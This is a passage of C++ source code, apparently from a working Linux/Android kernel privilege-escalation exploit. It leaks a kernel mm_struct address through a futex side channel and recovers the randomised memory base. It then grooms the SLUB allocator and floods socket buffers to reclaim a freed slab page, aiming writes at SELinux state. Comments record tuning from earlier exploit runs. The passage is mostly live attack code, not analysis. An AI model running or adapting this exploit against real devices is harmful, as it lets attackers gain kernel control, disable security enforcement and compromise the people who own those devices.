                if (sscanf(zline, " spanned %llu", &v) == 1) {
                    spanned = v;
                    have_span = true;
                    continue;
                }
                if (have_span && sscanf(zline, " start_pfn: %llu", &v) == 1) {
                    const unsigned long long lo = v << 12;
                    const unsigned long long hi = (v + spanned) << 12;
                    if (hi > lo) {
                        if (ram_lo == 0 || lo < ram_lo) ram_lo = lo;
                        if (hi > ram_hi) ram_hi = hi;
                    }
                    have_span = false;
                }
            }
            fclose(zf);
        }
        if (ram_lo == 0 || ram_hi <= ram_lo) {
            pr_warning("[memstart] zoneinfo unreadable; keeping static alias\n");
            return;
        }
        const uintptr_t page_offset = kernel::P0_PAGE_OFFSET;
        if (leaked <= page_offset) {
            pr_warning("[memstart] leaked below PAGE_OFFSET; keeping static alias\n");
            return;
        }
#define LSPRIVILEGE_MEMSTART_CONTROL 0
#if LSPRIVILEGE_MEMSTART_CONTROL
        {
            /* Control experiment: aim W1 at a harmless slot inside our own
             * payload page (the order-3 slab that is definitely mapped in the
             * linear map) to prove the chain completes when target is mapped. */
            const uintptr_t cbase = leaked & ~(kernel::ORDER3_SIZE - 1);
            const uintptr_t ctrl_va = cbase + 0x4000;
            const uintptr_t alias = session::g_exploit_session.addresses.data_alias(
                    lsprivilege::profile::selinux_enforcing());
            const uintptr_t cshift = ctrl_va - alias;
            session::g_exploit_session.addresses.direct_map_shift = cshift;
            pr_info("[memstart-control] leaked=0x%zx cbase=0x%zx ctrl_target=0x%zx alias=0x%zx shift=0x%zx\n",
                    leaked, cbase, ctrl_va, alias, cshift);
            pr_info("[memstart] leaked=0x%zx control ctrl_target=0x%zx shift=0x%zx\n",
                    leaked, ctrl_va, cshift);
            return;
        }
#endif
        /* memstart_addr = (1 - k) GiB: a linear-map VA is PAGE_OFFSET +
         * phys + (k-1) GiB.  The stale data_alias() value is PAGE_OFFSET +
         * (phys - 0x40000000), i.e. the k=0 (unrandomised memstart) address.
         * So the true VA = stale + k GiB, and the candidate search below
         * must shift by (k-1) GiB only to recover phys from the leaked VA. */
        const long long o = static_cast<long long>(leaked - page_offset);
        /* Candidate enumeration: every k whose implied physical address falls in
         * RAM is a possible real memstart.  A cold boot gets exactly one pick:
         * the 0-based index is read from $LSPRIVILEGE_HOME/memstart_pick (default
         * 0 so a fresh home always tries the smallest candidate first). */
        uint32_t candidates[256];
        int32_t n_cand = 0;
        for (int k = 0; k <= 247; ++k) {
            const long long probe = (static_cast<long long>(k) - 1) * (1LL << 30);
            const long long phys = o - probe;
            if (phys >= static_cast<long long>(ram_lo) &&
                phys < static_cast<long long>(ram_hi)) {
                candidates[n_cand++] = static_cast<uint32_t>(k);
            }
        }
        if (n_cand == 0) {
            pr_warning("[memstart] no candidate k for leaked=0x%zx; keeping static alias\n", leaked);
            return;
        }
        int32_t pick = 0;
        {
            const char *home = getenv("LSPRIVILEGE_HOME");
            char pick_path[256];
            snprintf(pick_path, sizeof(pick_path), "%s/memstart_pick", (home && home[0]) ? home : ".");
            FILE *pf = fopen(pick_path, "r");
            if (pf != nullptr) {
                int32_t v = -1;
                if (fscanf(pf, "%d", &v) == 1 && v >= 0) pick = v;
                fclose(pf);
            }
        }
        const int32_t pick_idx = pick % n_cand;
        const uint32_t chosen_k = candidates[pick_idx];
        const uintptr_t shift = static_cast<uintptr_t>(chosen_k) << 30;
        session::g_exploit_session.addresses.direct_map_shift = shift;
        session::g_exploit_session.addresses.memstart_k = chosen_k;
        session::g_exploit_session.addresses.memstart_k_locked = true;
        for (int32_t i = 0; i < n_cand; ++i) {
            pr_info("[memstart] candidate[%d]=k%u\n", i, candidates[i]);
        }
        pr_info("[memstart] leaked=0x%zx O=0x%llx ram=[0x%llx,0x%llx) candidates=%d pick_idx=%d k=%u shift=0x%llx selinux_target=0x%zx\n",
                leaked, static_cast<unsigned long long>(o), ram_lo, ram_hi, n_cand, pick_idx, chosen_k,
                static_cast<unsigned long long>(shift),
                session::g_exploit_session.addresses.data_alias(
                        lsprivilege::profile::selinux_enforcing()));
        pr_info("[memstart] cached k=%u shift=0x%llx (locked for this boot)\n", chosen_k,
                static_cast<unsigned long long>(shift));
    }

    void run_predrain_sends(unsigned target_sends) {
        auto &pairs = session::g_exploit_session.heap.predrain_pairs;
        release_predrain_pages();
        const long long memfree_before = read_memfree_kb();
        struct iovec iov{};
        iov.iov_base = skb_buf();
        iov.iov_len = kernel::SKB_SEND_SIZE;
        struct msghdr msg{};
        msg.msg_iov = &iov;
        msg.msg_iovlen = 1;
        unsigned total = 0;
        unsigned full64 = 0;
        unsigned partial = 0;
        unsigned eagain = 0;
        unsigned long long total_bytes = 0;
        int32_t sndbuf_actual = -1;
        while (total < target_sends) {
            std::array<int32_t, 2> sv{-1, -1};
            if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv.data()) != 0) {
                pr_error("predrain: socketpair failed errno=%d\n", errno);
                break;
            }
            int32_t sndbuf = 1 << 24;
            (void) setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
            socklen_t sndbuf_len = sizeof(sndbuf_actual);
            (void) getsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &sndbuf_actual, &sndbuf_len);
            int32_t flags = fcntl(sv[0], F_GETFL, 0);
            if (flags >= 0) {
                (void) fcntl(sv[0], F_SETFL, flags | O_NONBLOCK);
            }
            unsigned pair_sent = 0;
            while (total < target_sends) {
                errno = 0;
                ssize_t r = sendmsg(sv[0], &msg, MSG_DONTWAIT);
                if (r <= 0) {
                    if (r < 0) {
                        eagain++;
                    }
                    break;
                }
                total++;
                pair_sent++;
                total_bytes += static_cast<unsigned long long>(r);
                if (r == static_cast<ssize_t>(kernel::SKB_SEND_SIZE)) {
                    full64++;
                } else {
                    partial++;
                }
            }
            if (pair_sent == 0) {
                pr_error("predrain: socketpair accepted nothing errno=%d\n", errno);
                (void) close(sv[0]);
                (void) close(sv[1]);
                break;
            }
            pairs.push_back(sv);
        }
        const long long memfree_after = read_memfree_kb();
        pr_info("[spray] predrain sends=%d/%d pairs=%d memfree=%lldkB->%lldkB\n",
                static_cast<int>(total), static_cast<int>(target_sends),
                static_cast<int>(pairs.size()), memfree_before, memfree_after);
        pr_info("[spray] predrain stats: full64=%u partial=%u bytes=%llu avg=%llu sndbuf=%d eagain=%u\n",
                full64, partial, total_bytes,
                total ? (total_bytes / total) : 0ULL,
                static_cast<int>(sndbuf_actual), eagain);
    }

    uintptr_t prepare_kernel_page(const memory::WriteRequest *request) {
        struct timespec t_spray;
        clock_gettime(CLOCK_MONOTONIC, &t_spray);
        /* Release every userspace reference from the preceding write before the
         * context arrays are replaced. Keeping the final post-spray memfd pinned
         * leaked one mm_struct per stage and progressively poisoned later sprays. */
        pr_info("[memstart] prepare enter: MemFree=%lldkB (before releasing prior spray fds)\n",
                read_memfree_kb());
        close_reclaim_sockets();
        release_predrain_pages();
        pr_info("[memstart] prepare after release: MemFree=%lldkB\n", read_memfree_kb());
        cleanup_page_prepare_state();
        mm_objs_per_slab = kernel::ORDER3_SIZE /
                           session::g_exploit_session.profile.mm_struct_stride(kernel::MM_STRUCT_SZ);
        align_mm_cache_boundary();
        log_mem_state("after_align");
        prepare_ctxs();

        session::g_exploit_session.heap.skb_buffer = std::make_unique<unsigned char[]>(kernel::SKB_SEND_SIZE);
        memset(skb_buf(), 0x41, kernel::SKB_SEND_SIZE);

        for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
            prepare_ctx.childs[i] = clone_child();
            prepare_ctx.memfds[i] = open_memfd(prepare_ctx.childs[i]);
        }

        for (size_t i = 0; i < spray_ctx.childs.size(); i++) {
            spray_ctx.childs[i] = clone_child();
            spray_ctx.memfds[i] = open_memfd(spray_ctx.childs[i]);
        }

        int32_t cpu_count = static_cast<int32_t>(sysconf(_SC_NPROCESSORS_ONLN));
        kernelsnitch::KernelSnitchOwner snitch = kernelsnitch::KernelSnitchOwner::create(
            session::g_exploit_session.profile.mm_struct_stride(kernel::MM_STRUCT_SZ),
            kernel::MM_ORDER, static_cast<size_t>(cpu_count), lsprivilege::profile::kernelsnitch_collisions(), 1,
            static_cast<size_t>(config::runtime_config_snapshot().main_cpu));
        /* The forked leak child borrows the shared mmap context through this
         * compatibility alias; the owner remains the only releaser. */
        auto clear_snitch_alias =
                make_scope_exit([]() noexcept { ks = nullptr; });
        ks = snitch.get();
        pr_info("[spray] mm spray + kernelsnitch ready (cpu=%d) +%lldms\n",
                cpu_count, ms_since(&t_spray));

        for (size_t i = 0; i < pre_ctx.childs.size(); i++) {
            pre_ctx.childs[i] = clone_child();
        }
        child_leak = ChildProcess(clone_leak_child());
        for (size_t i = 0; i < post_ctx.childs.size(); i++) {
            post_ctx.childs[i] = clone_child();
        }

        for (size_t i = 0; i < pre_ctx.childs.size(); i++) {
            pre_ctx.memfds[i] = open_memfd(pre_ctx.childs[i]);
        }
        session::g_exploit_session.heap.leak_memfd.reset(open_memfd(child_leak.get()));
        for (size_t i = 0; i < post_ctx.childs.size(); i++) {
            post_ctx.memfds[i] = open_memfd(post_ctx.childs[i]);
        }

        for (size_t i = 0; i < pre_ctx.childs.size(); i++) {
            kill_child(pre_ctx.childs[i]);
        }
        for (size_t i = 0; i < post_ctx.childs.size(); i++) {
            kill_child(post_ctx.childs[i]);
        }
        for (size_t i = 0; i < spray_ctx.childs.size(); i++) {
            kill_child(spray_ctx.childs[i]);
        }
        pr_info("[spray] finding futex collisions... +%lldms\n",
                ms_since(&t_spray));
        {
            struct timespec t_wait;
            clock_gettime(CLOCK_MONOTONIC, &t_wait);
            const pid_t leak_pid = child_leak.get();
            int32_t leak_status = 0;
            pid_t wp = 0;
            long long last_beat = 0;
            for (;;) {
                wp = waitpid(leak_pid, &leak_status, WNOHANG);
                if (wp == leak_pid) {
                    child_leak.mark_reaped();
                    break;
                }
                if (wp < 0) {
                    pr_warning("waitpid leak child: %m\n");
                    child_leak.mark_reaped();
                    break;
                }
                long long waited = ms_since(&t_wait);
                uint32_t timeout_ms =
                        session::g_exploit_session.profile.execution()
                        ->heap_kernelsnitch_timeout_ms;
                if (static_cast<uint64_t>(waited) >= timeout_ms) {
                    pr_warning("leak child stuck >%ums, killing it\n", timeout_ms);
                    (void) child_leak.terminate_and_wait(SIGKILL);
                    break;
                }
                if (waited - last_beat >= 2000) {
                    size_t scan_done = ks->scan_done;
                    size_t scan_total = ks->total_futexes;
                    if (scan_done > scan_total) scan_done = scan_total;
                    size_t scan_id = (scan_done * 4096) | ((scan_done * 8) % 4096);
                    if (scan_id > static_cast<size_t>FUTEX_SZ) scan_id = static_cast<size_t>FUTEX_SZ;
                    pr_info("[spray]   still finding collisions (%llds) %zu%% "
                            "(futex 0x%zx/0x%zx)...\n",
                            waited / 1000,
                            scan_total ? scan_done * 100 / scan_total : 0,
                            scan_id, (size_t) FUTEX_SZ);
                    last_beat = waited;
                }
                usleep(50000);
            }
            if (wp == leak_pid &&
                (!WIFEXITED(leak_status) || WEXITSTATUS(leak_status) != 0)) {
                pr_warning("leak child exit status=%d\n", leak_status);
            }
        }
        if (!snitch.has_collisions()) {
            pr_warning("[spray] futex collisions not found\n");
            snitch.reset();
            for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
                kill_child(prepare_ctx.childs[i]);
            }
            cleanup_page_prepare_state();
            return 0;
        }

        pr_info("[spray] futex collisions found +%lldms\n",
                ms_since(&t_spray));
        (void) snitch.scan();
        pr_info("[spray] mm_struct leaked=0x%zx +%lldms\n",
                snitch.result(), ms_since(&t_spray));
        log_mem_state("after_leak");
        uintptr_t leaked = snitch.result();
        /* the tag nibble replaces bits 56-59; 0xf restores the canonical VA */
        leaked |= static_cast<uintptr_t>(0xf) << 56;
        (session::g_exploit_session.heap.current.last_mm_struct) = leaked;
        pr_info("[obs] after_leak leaked=0x%zx pfn=0x%lx\n", leaked,
                static_cast<unsigned long>(leaked >> 12));
        /* mm_structs live in the direct map */
        if (leaked == static_cast<uintptr_t>(-1) ||
            leaked < kernel::KERNELSNITCH_IDENTITY_START ||
            leaked >= kernel::g_direct_map_end) {
            pr_warning("KernelSnitch mm_struct leak failed\n");
            snitch.reset();
            for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
                kill_child(prepare_ctx.childs[i]);
            }
            cleanup_page_prepare_state();
            return 0;
        }
        apply_memstart_shift(leaked);

        uintptr_t base = leaked & ~(kernel::ORDER3_SIZE - 1);
        if (!prepare_skb_payload(base, request)) {
            snitch.reset();
            for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
                kill_child(prepare_ctx.childs[i]);
            }
            cleanup_page_prepare_state();
            return 0;
        }

        session::g_exploit_session.heap.current.state = memory::PayloadPageState::Current;
        std::array<int32_t, 2> pcp_shaping_sv{};
        SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, pcp_shaping_sv.data()));

        struct iovec iov{};
        iov.iov_base = skb_buf();
        iov.iov_len = kernel::SKB_SEND_SIZE;

        struct msghdr msg{};
        msg.msg_iov = &iov;
        msg.msg_iovlen = 1;

        SYSCHK(sendmsg(pcp_shaping_sv[0], &msg, 0));

        /* Pin before predrain: the predrain sends are the longest part of this
         * phase, and the freeze/drain below must stay on main_cpu so every put
         * lands on the same per-cpu SLUB partial list.  A /proc read or an
         * unpinned sleep inside the loop lets another task run on this CPU and
         * steal the c->partial head (or migrate us), and then pobjects never
         * accumulates past cpu_partial. */
        kernel::pin_to_core(static_cast<size_t>(config::runtime_config_snapshot().main_cpu));
        sched_yield();
        sched_yield();
        sched_yield();
        sched_yield();
        pr_info("[pin] freeze start cpu=%d main_cpu=%d\n", sched_getcpu(),
                config::runtime_config_snapshot().main_cpu);
        run_predrain_sends(kernel::PREDRAIN_SENDS);
        pr_info("[pin] after predrain cpu=%d\n", sched_getcpu());
        for (size_t i = 0; i < pre_ctx.childs.size(); i++) {
            SYSCHK(close(pre_ctx.memfds[i]));
            pre_ctx.memfds[i] = -1;
        }
        for (size_t i = 0; i < post_ctx.childs.size() - 1; i++) {
            SYSCHK(close(post_ctx.memfds[i]));
            post_ctx.memfds[i] = -1;
        }
        for (size_t i = 0; i < spray_ctx.childs.size(); i += mm_objs_per_slab) {
            SYSCHK(close(spray_ctx.memfds[i]));
            spray_ctx.memfds[i] = -1;
        }

        SYSCHK(close(pcp_shaping_sv[0]));
        SYSCHK(close(pcp_shaping_sv[1]));
        /* Reap the snitch child's memfd: closing it is what drops the
         * mm_struct reference the spray depends on (the previous SYSCHK_pr
         * expansion dropped the close call). */
        const int32_t leak_fd = session::g_exploit_session.heap.leak_memfd.release();
        if (close(leak_fd) != 0) {
            pr_error("SYSCHK(close(memfd_leak)): %m\n");
        }
        session::g_exploit_session.heap.leak_memfd.reset();
        pr_info("[pin] after closes cpu=%d\n", sched_getcpu());
        /* 4.14 SLUB: the emptied mm_struct slabs (the leak slab and the other
         * slabs touched above) stay frozen on this CPU's partial list.  The
         * post-spray slab is still the active cpu slab (frozen, inuse 1), so
         * it is NOT on that list: the list holds the leak slab plus the six
         * spray slabs, i.e. pobjects = 7 here (one per frozen slab).  The list
         * is only drained into the node partial list / buddy once pobjects
         * exceeds s->cpu_partial (13 for an 896-byte object; the generic table
         * tops out at 30).  The predrain above ran before the closes and the
         * whole freeze/drain is one CPU-pinned, log-free tight run: free one
         * object in each of up to 48 prepare slabs.  As soon as the sum passes
         * the threshold (k=7 if undisturbed) unfreeze_partials flushes the
         * frozen slabs to the node partial list (active_objs falls as nr_free
         * rises) and discards the empty leak slab on a later threshold hit. */
        for (size_t k = 0; k < 48; k++) {
            const size_t idx = k * mm_objs_per_slab;
            if (idx >= prepare_ctx.childs.size()) {
                break;
            }
            kill_child(prepare_ctx.childs[idx]);
            prepare_ctx.childs[idx] = 0;
            SYSCHK(close(prepare_ctx.memfds[idx]));
            prepare_ctx.memfds[idx] = -1;
        }
        pr_info("[pin] after drain cpu=%d\n", sched_getcpu());
        /* 4.14 OPLUS multi-free-area: the drained order-3 slab block lands in
         * one of four pfn-sorted free buckets inside the Normal zone, so a few
         * hundred sends rarely get that exact block back.  Flood the order-3
         * frag allocator right after the drain (no /proc read in between - an
         * order-0 allocation could split the freed block) with fresh
         * socketpairs until the free pool is nearly exhausted; the drained
         * block is then almost certainly held by one of our skb frags.  Pairs
         * are parked in heap.predrain_pairs so release_predrain_pages() closes
         * them later. */
        int32_t reclaim_ok = 0;
        int32_t reclaim_errno = 0;
        int32_t reclaim_pairs = 0;
        const int32_t flood_target = static_cast<int32_t>(kernel::SKB_RECLAIM_FLOOD_SENDS);
        auto &flood_pairs = session::g_exploit_session.heap.predrain_pairs;
        long long z_dma = -1;
        long long z_normal = -1;
        long long z_movable = -1;
        read_zone_free(&z_dma, &z_normal, &z_movable);
        pr_info("[flood] begin target=%d dma_free=%lld normal_free=%lld movable_free=%lld\n",
                flood_target, z_dma, z_normal, z_movable);
        bool flood_lowmem_stop = false;
        /* flood2 (32000 sends, no stop) was the first landed run; keep the same
         * behaviour for now and only observe per-zone free pages. */
        /* flood4: a 12000-page stop tripped after only 576 sends (no landing);
         * flood5: fixed 60000-send cap (below the ~74k OOM point of flood3c),
         * stop line disabled so the flood is not cut short by free-page dips. */
        const bool flood_lowmem_stop_enabled = false;
        int32_t flood_next_milestone = 2000;
        while (reclaim_ok < flood_target && !flood_lowmem_stop) {
            std::array<int32_t, 2> fsv{-1, -1};
            if (socketpair(AF_UNIX, SOCK_STREAM, 0, fsv.data()) != 0) {
                reclaim_errno = errno;
                break;
            }
            int32_t fsndbuf = 1 << 24;
            (void) setsockopt(fsv[0], SOL_SOCKET, SO_SNDBUF, &fsndbuf, sizeof(fsndbuf));
            int32_t fflags = fcntl(fsv[0], F_GETFL, 0);
            if (fflags >= 0) {
                (void) fcntl(fsv[0], F_SETFL, fflags | O_NONBLOCK);
            }
            int32_t pair_sent = 0;
            while (reclaim_ok < flood_target) {
                errno = 0;
                ssize_t sent = sendmsg(fsv[0], &msg, MSG_DONTWAIT);
                if (sent <= 0) {
                    if (sent < 0) {
                        reclaim_errno = errno;
                    }
                    break;
                }
                reclaim_ok++;
                pair_sent++;
                if ((reclaim_ok & 0x3f) == 0) {
                    read_zone_free(&z_dma, &z_normal, &z_movable);
                    if (reclaim_ok >= flood_next_milestone) {
                        flood_next_milestone = reclaim_ok + 2000;
                        pr_info("[flood] sends=%d dma_free=%lld normal_free=%lld movable_free=%lld\n",
                                reclaim_ok, z_dma, z_normal, z_movable);
                    }
                    /* stop the flood once lowmem (DMA + Normal) falls below the
                     * safety line, well above the OOM point observed in flood3c
                     * (~14k pages left at the panic; free pools plateau at ~7k) */
                    if (flood_lowmem_stop_enabled && z_dma >= 0 && z_normal >= 0 &&
                        z_dma + z_normal < static_cast<long long>(kernel::SKB_RECLAIM_LOWMEM_STOP_PAGES)) {
                        flood_lowmem_stop = true;
                        pr_info("[flood] lowmem stop at sends=%d dma_free=%lld normal_free=%lld\n",
                                reclaim_ok, z_dma, z_normal);
                        break;
                    }
                }
            }
            if (pair_sent == 0) {
                (void) close(fsv[0]);
                (void) close(fsv[1]);
                break;
            }
            flood_pairs.push_back(fsv);
            reclaim_pairs++;
            if (flood_lowmem_stop) {
                break;
            }
        }
        read_zone_free(&z_dma, &z_normal, &z_movable);
        pr_info("[spray] reclaim flood sends ok=%d/%d pairs=%d errno=%d lowmem_stop=%d dma_free=%lld normal_free=%lld movable_free=%lld\n",
                reclaim_ok, flood_target, reclaim_pairs, reclaim_errno, flood_lowmem_stop ? 1 : 0,
                z_dma, z_normal, z_movable);
        log_mem_state("after_reclaim");
        pr_info("[spray] payload ready +%lldms\n", ms_since(&t_spray));
        snitch.reset();

        for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
            if (prepare_ctx.memfds[i] >= 0) {
                SYSCHK(close(prepare_ctx.memfds[i]));
                prepare_ctx.memfds[i] = -1;
            }
            kill_child(prepare_ctx.childs[i]);
        }

        return base;
    }

    uintptr_t prepare_good_kernel_page(const memory::WriteRequest &request) {
        uint32_t max_attempts = session::g_exploit_session.profile.heap_prepare_max_attempts();
        struct timespec t_good;
        clock_gettime(CLOCK_MONOTONIC, &t_good);
        struct timespec deadline = t_good;
        uint64_t timeout_ns =
                static_cast<uint64_t>(session::g_exploit_session.profile.heap_prepare_timeout_ms()) * 1000000ULL;
        deadline.tv_sec += static_cast<time_t>(timeout_ns / 1000000000ULL);
        deadline.tv_nsec += static_cast<long>(timeout_ns % 1000000000ULL);
        if (deadline.tv_nsec >= 1000000000L) {
            deadline.tv_sec++;
            deadline.tv_nsec -= 1000000000L;
        }
        for (uint32_t attempt = 1; attempt <= max_attempts; attempt++) {
            uintptr_t base = prepare_kernel_page(&request);
            if (base) {
                memory::PayloadWriteLayout layout = {
                    .parent = (session::g_exploit_session.heap.current.fake_parent),
                    .right = (session::g_exploit_session.heap.current.fake_right),
                    .left = (session::g_exploit_session.heap.current.fake_left),
                    .fops = (session::g_exploit_session.heap.current.fake_fops),
                };
                if (!payload_write_layout_matches_request(&request, &layout)) {
                    pr_warning("payload arm mismatch preserve_child=%d right=%016zx\n",
                               request.preserve_child, layout.right);
                } else if (!payload_write_layout_accepts_page(&request, &layout)) {
                    if (request.require_usr_write) {
                        const unsigned owner = static_cast<unsigned>((layout.right >> 16) & 0xffu);
                        const unsigned poss = static_cast<unsigned>((layout.right >> 24) & 0xffu);
                        pr_warning("page %016zx fails W5 key perm gate (right=%016zx owner=0x%02x poss=0x%02x owner_write=%u owner_or_poss_search=%u); taking another\n",
                                   base, layout.right, owner, poss,
                                   (owner >> 2) & 1u, ((owner | poss) >> 3) & 1u);
                    } else {
                        pr_warning("page %016zx stores an even byte over "
                                   "selinux_state.initialized; taking another\n", base);
                    }
                } else {
                    pr_info("prepare_kernel_page ok attempt=%u +%lldms\n", attempt,
                            ms_since(&t_good));
                    return base;
                }
            }
            struct timespec now;
            clock_gettime(CLOCK_MONOTONIC, &now);
            if (now.tv_sec > deadline.tv_sec ||
                (now.tv_sec == deadline.tv_sec && now.tv_nsec >= deadline.tv_nsec)) {
                pr_warning("prepare_kernel_page timeout after %u attempts\n", attempt);
                break;
            }
            pr_warning("prepare_kernel_page retry %u/%u +%lldms\n", attempt,
                       max_attempts, ms_since(&t_good));
        }
        return 0;
    }
} // namespace lsprivilege::support
